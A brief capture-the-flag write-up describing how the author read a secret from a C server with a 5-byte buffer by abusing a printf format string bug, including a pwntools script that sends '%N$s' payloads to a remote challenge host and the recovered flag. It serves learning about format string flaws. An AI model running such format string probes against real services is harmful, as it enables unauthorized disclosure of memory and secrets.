# Short Local Read

## Contexto

The goal was to read the variable secret_value again using the format string vulnerability. The only difference was the size of the buffer. On this challenge the size of the buffer was of 5 bytes, so the read was only of 4 bytes.

## How did I got the flag

After looking to the given file in C, I could understand that the sever had the vulnerability on the printf(buffer), as the first challenge. Noticing the size difference of the buffer I could understand that sending a message to get the content of the next values of the stack wouldn't work. Although, I could use the same script with the positional argument in python, deciding to just change a bit, on this one I did a loop that went from the position 1 to 9 of the stack. knowing that the buffer had a size of 5 and the read was of 4 bytes, I could only get to theses stack positions.


```python
from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25192

for n in range(1,10):

    s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

    msg = f'%{n}$s'.encode() # '%N$s' -> Its a positional argument, we choose the position that we want
    s.sendline(msg)
    resposta = s.recvall()

    print(n, resposta)

```

## Flag -> Curiosily was on the same position as the first challenge.

SSof{Positional_arguments_FTW} -> It was on the position 7.

